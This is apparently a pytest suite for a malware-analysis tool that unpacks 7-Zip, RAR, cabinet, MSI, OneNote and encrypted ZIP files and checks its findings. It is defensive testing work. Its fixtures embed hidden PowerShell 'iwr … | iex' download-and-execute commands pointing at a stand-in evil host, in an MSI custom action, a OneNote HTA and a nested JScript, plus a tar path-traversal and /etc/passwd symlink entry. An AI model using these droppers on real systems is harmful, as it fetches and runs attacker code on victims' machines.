"""7-Zip, RAR, cabinet, installer, OneNote and single-file archives, made by packbuild.py. All addresses are invented."""
import bz2, gzip, io, lzma, struct, tarfile, zlib
import pytest
import docbuild as b, packbuild as p
from slk import aes, archive, cab, filetype as ft, msi, ole, onenote, pipeline, rar, sevenzip

U = 'http://files.evil-host.buzz/a.bin'
TEXT = b'abcdefgh' * 40 + bytes(range(256)) + b'The quick brown fox. ' * 20
CODE = b''.join(b'\x55\xe8' + struct.pack('<i', 2000 - 7 * i) + b'\x90' for i in range(200)) + b'\x0f\x84\x10\0\0\0\xe9\x05\0\0\0tail of the code' * 3
FILES = {'a.txt': TEXT, 'd/b.bin': CODE}
what = lambda a, *levels: {f['what'] for f in a['findings'] if not levels or f['strength'] in levels}
files = lambda a: {c['name']: c['data'] for c in a['children']}


def test_aes_published_examples():
    """FIPS 197 appendix C, and NIST SP 800-38A F.2.5."""
    for n, c in ((16, '69c4e0d86a7b0430d8cdb78070b4c55a'), (24, 'dda97ca4864cdfe06eaf70a0ec0d7191'), (32, '8ea2b7ca516745bfeafc49904b496089')):
        d = bytes.fromhex('00112233445566778899aabbccddeeff'); assert aes.ecb_encrypt(bytes(range(n)), d).hex() == c and aes.cbc_decrypt(bytes(range(n)), bytes(16), bytes.fromhex(c)) == d
    k = bytes.fromhex('603deb1015ca71be2b73aef0857d77811f352c073b6108d72d9810a30914dff4')
    assert aes.cbc_decrypt(k, bytes(range(16)), bytes.fromhex('f58c4c04d6e5f1ba779eabfb5f7bfbd6 9cfc4e967edb808d679f777bc6702c7d')).hex() == '6bc1bee22e409f96e93d7e117393172aae2d8a571e03ac9c9eb76fac45af8e51'


def _zip_coder(i, size): return [dict(id=i, size=size)]
BODY = TEXT + CODE
BCJ2 = p.bcj2(BODY)
METHODS = {
    'lzma': {}, 'stored': dict(coders=_zip_coder(b'\0', len(BODY)), packs=[BODY]), 'bzip2': dict(coders=_zip_coder(b'\x04\x02\x02', len(BODY)), packs=[bz2.compress(BODY)]),
    'deflate': dict(coders=_zip_coder(b'\x04\x01\x08', len(BODY)), packs=[zlib.compress(BODY)[2:-4]]),
    'lzma2': dict(coders=[dict(id=b'\x21', props=b'\x08', size=len(BODY))], packs=[lzma.compress(BODY, lzma.FORMAT_RAW, filters=[dict(id=lzma.FILTER_LZMA2, dict_size=65536)])]),
    'bcj2': dict(coders=[*map(p.LZ, BCJ2[2::-1]), dict(id=b'\x03\x03\x01\x1b', ins=4, size=len(BODY))], packs=[*map(p.squash, BCJ2[:3]), BCJ2[3]], binds=[(3, 2), (4, 1), (5, 0)], packed=(2, 1, 0, 6))}

@pytest.mark.parametrize('m', METHODS)
def test_7z_methods(m):
    a = archive.analyze_7z(p.sevenz(FILES, **METHODS[m])); assert files(a) == FILES and not a['findings']

def test_7z_x86_filter():
    f = [dict(id=lzma.FILTER_X86), dict(id=lzma.FILTER_LZMA2, dict_size=65536)]; x = sevenzip._filter(dict(id=lzma.FILTER_X86), lzma.decompress(lzma.compress(BODY, lzma.FORMAT_RAW, filters=f), lzma.FORMAT_RAW, filters=f[1:]))
    assert x == BODY and lzma.decompress(lzma.compress(BODY, lzma.FORMAT_RAW, filters=f), lzma.FORMAT_RAW, filters=f[1:]) != BODY

def test_7z_locked():
    a = archive.analyze_7z(p.sevenz(FILES, hide='infected')); assert files(a) == FILES and 'protected with a common password' in what(a, 'medium')
    a = archive.analyze_7z(p.sevenz(FILES, hide='Zq9!x')); assert not a['children'] and any(w.startswith('NOT OPENED: files need a password') for w in what(a))

def test_7z_damage_is_reported():
    raw = p.sevenz(FILES); assert any('NOT OPENED' in w for w in what(archive.analyze_7z(raw[:200])))
    bad = bytearray(raw); bad[60] ^= 1; a = archive.analyze_7z(bytes(bad)); assert not a['children'] and any('NOT OPENED' in w for w in what(a))
    a = archive.analyze_7z(p.sevenz(FILES, coders=_zip_coder(b'\x03\x04\x01', len(BODY)), packs=[BODY])); assert not a['children'] and any('NOT OPENED' in w for w in what(a))


@pytest.mark.parametrize('kind', [0, 1, 0x1003, 0x1002, 0x1502])
def test_cab(kind):
    fs = dict(FILES, big=b'0123456789' * 9000) if kind != 0x1003 else FILES
    a = archive.analyze_cab(p.cab(fs, kind)); assert files(a) == fs and not a['findings']

def test_cab_damage_is_reported():
    raw = bytearray(p.cab(FILES)); raw[-5] ^= 1; a = archive.analyze_cab(bytes(raw)); assert not a['children'] and any('checksum' in w for w in what(a))
    raw = p.cab(FILES, 5); assert any('unknown compression' in w for w in what(archive.analyze_cab(raw)))


@pytest.mark.parametrize('make,args', [(p.rar5, {}), (p.rar5, dict(method=0)), (p.rar5, dict(calls=True)), (p.rar5, dict(pwd='infected')), (p.rar5, dict(pwd='infected', hide=True)), (p.rar5, dict(pwd='infected', method=0)),
                                       (p.rar4, {}), (p.rar4, dict(method=0)), (p.rar4, dict(pwd='infected')), (p.rar4, dict(pwd='infected', method=0))])
def test_rar(make, args):
    a = archive.analyze_rar(make(FILES, **args)); assert files(a) == FILES and bool(what(a, 'medium')) == ('pwd' in args) and not any('NOT OPENED' in w for w in what(a))

@pytest.mark.parametrize('make,args', [(p.rar5, {}), (p.rar5, dict(hide=True)), (p.rar4, {})])
def test_rar_unknown_password(make, args):
    a = archive.analyze_rar(make(FILES, pwd='Zq9!x', **args)); assert not a['children'] and any(w.startswith('NOT OPENED: files need a password') for w in what(a))

@pytest.mark.parametrize('make', [p.rar4, p.rar5])
def test_rar_damage_is_reported(make):
    raw = bytearray(make(FILES, method=0)); i = raw.index(b'quick'); raw[i] ^= 1
    a = archive.analyze_rar(bytes(raw)); assert list(files(a)) == ['d/b.bin'] and any('checksum' in w for w in what(a))
    assert any('NOT OPENED' in w for w in what(archive.analyze_rar(make(FILES)[:300])))

def test_rar4_filters_undo_their_transform():
    """Delta over 3 channels, and the paeth-like picture filter on a flat area."""
    d = bytes(range(0, 250, 5)); enc = b''.join(bytes((d[i - 3] if i >= 3 else 0) - d[i] & 255 for i in range(c, len(d), 3)) for c in range(3)); assert rar._delta(enc, 3) == d
    assert rar._rgb(bytes([246]) + bytes(3) + bytes([246]) + bytes(3) + bytes([246]) + bytes(3), 6, 99) == b'\x0a' * 12


def test_single_files_and_tar():
    for raw, n in ((gzip.compress(TEXT), 'content'), (bz2.compress(TEXT), 'content'), (lzma.compress(TEXT), 'content')): assert files(archive.analyze_single(raw)) == {n: TEXT}
    t = io.BytesIO()
    with tarfile.open(fileobj=t, mode='w') as x:
        i = tarfile.TarInfo('../up.txt'); i.size = 2; x.addfile(i, io.BytesIO(b'hi')); l = tarfile.TarInfo('link'); l.type, l.linkname = tarfile.SYMTYPE, '/etc/passwd'; x.addfile(l)
    assert files(archive.analyze_tar(t.getvalue())) == {'../up.txt': b'hi'}
    assert any('NOT OPENED' in w for w in what(archive.analyze_single(gzip.compress(TEXT)[:30] + b'\xff' * 9)))


def _winzip(d, pwd):
    import hashlib, hmac
    k = hashlib.pbkdf2_hmac('sha1', pwd, b'S' * 16, 1000, 66); z = zlib.compress(d)[2:-4]; e = aes.ctr_zip(k[:32], z); body = b'S' * 16 + k[64:] + e + hmac.new(k[32:64], e, 'sha1').digest()[:10]
    x = struct.pack('<HHHHBH', 0x9901, 7, 2, 0x4541, 3, 8); h = struct.pack('<5H3I2H', 51, 1, 99, 0, 0, 0, len(body), len(d), 5, len(x))
    c = b'PK\1\2' + struct.pack('<H', 51) + h[:26] + struct.pack('<HHHII', 0, 0, 0, 0, 0) + b'a.exe' + x; loc = b'PK\3\4' + h + b'a.exe' + x + body
    return loc + c + b'PK\5\6' + struct.pack('<4H2IH', 0, 0, 1, 1, len(c), len(loc), 0)

def test_winzip_aes():
    a = archive.analyze(_winzip(TEXT, b'infected')); assert files(a) == {'a.exe': TEXT} and 'protected with a common password' in what(a, 'medium')
    assert not archive.analyze(_winzip(TEXT, b'Zq9!x'))['children']


CA = [('Action', 's'), ('Type', 2), ('Source', 's'), ('Target', 's')]
def test_msi_actions_and_contents():
    raw = b.ole(p.msi({'CustomAction': (CA, [('Go', 50, 'PS', f'powershell -w hidden iwr {U} | iex'), ('Lib', 1, 'Bin', 'Start'), ('Path', 51, 'DIR', '[X]')]), 'Property': ([('Property', 's'), ('Value', 's')], [('ProductName', 'Setup')])},
                      {'Binary.Bin': b'MZ' + bytes(5000), 'data.cab': p.cab(FILES)}))
    a = msi.analyze(raw); assert set(files(a)) == {'Binary.Bin', 'data.cab'} and U in {i['value'] for i in a['iocs']} and what(a, 'strong', 'decisive', 'medium')
    assert 'runs something during installation' in what(a, 'weak') and a['text'].count('\n') == 1 and 'Path' not in a['text']
    at = raw.index(files(a)['data.cab']); assert next(c['offset'] for c in a['children'] if c['name'] == 'data.cab') == at

def test_ordinary_msi_says_little():
    a = msi.analyze(b.ole(p.msi({'CustomAction': (CA, [('Reg', 34, 'SYS', 'regsvr32.exe /s my.dll')])}))); assert what(a) == {'runs something during installation'} and not what(a, 'medium', 'strong', 'decisive')

def test_big_sector_ole():
    """Files with 4096-byte sectors (installers over 30 MB) keep stream sizes in 64 bits; they used to be read as empty."""
    def sec(b_): return b_.ljust(4096, b'\0')
    ent = lambda n, k, kid, start, size: (n + '\0').encode('utf-16le').ljust(64, b'\0') + struct.pack('<HBB3I', 2 * len(n) + 2, k, 1, *[b.FREE] * 2, kid) + bytes(36) + struct.pack('<IQ', start, size)
    head = bytes.fromhex('d0cf11e0a1b11ae1') + bytes(16) + struct.pack('<HHHHH', 0x3E, 4, 0xFFFE, 12, 6) + bytes(6) + struct.pack('<9I', 1, 1, 0, 0, 4096, b.END, 0, b.END, 0) + struct.pack('<109I', 2, *[b.FREE] * 108)
    fat = struct.pack('<5I', b.END, b.FREE, 0xFFFFFFFD, 4, b.END) + b'\xff' * (4096 - 20); data = bytes(range(250)) * 20
    raw = sec(head) + sec(ent('Root Entry', 5, 1, b.END, 0) + ent('A', 2, b.FREE, 3, 5000)) + sec(b'') + fat + data.ljust(8192, b'\0')
    assert [(s['path'], s['data']) for s in ole.streams(raw)] == [('A', data)]


def test_onenote():
    hta = f'<script language="VBScript">CreateObject("WScript.Shell").Run "powershell iwr {U} | iex"</script>'.encode(); raw = p.one([b'\x89PNG\r\n\x1a\n' + bytes(50), hta], ['Open.hta', 'photo.png'])
    assert ft.identify(raw, 'a.one') == ft.ONENOTE
    a = onenote.analyze(raw); assert [c['data'] for c in a['children']] == [hta] and raw[a['children'][0]['offset']:].startswith(hta) and 'carries a program or script' in what(a, 'strong') and 'names a program or script as attachment' in what(a, 'medium')
    a = onenote.analyze(p.one([b'\x89PNG\r\n\x1a\n' + bytes(50)], ['photo.png'])); assert not a['children'] and not a['findings']
    assert any('cut short' in w for w in what(onenote.analyze(raw[:-60])))


def test_containers_lead_to_the_script(tmp_path):
    """A script inside a cabinet inside 7-Zip inside RAR is reached, and the archive carries its rating."""
    js = f'new ActiveXObject("WScript.Shell").Run("powershell -w hidden iwr {U} | iex", 0);'.encode()
    d = tmp_path / 'c'; d.mkdir(); (d / 'mail.rar').write_bytes(p.rar5({'x.7z': p.sevenz({'y.cab': p.cab({'run.js': js})})}))
    res = pipeline.run_case(str(d), str(tmp_path / 'o')); assert any(r['file'].endswith('run.js') for r in res['files']) and not any('NOT OPENED' in f for r in res['files'] for f in r['flags'])
    assert any(i['value'] == U for x in res['docs'] for i in x['iocs'])
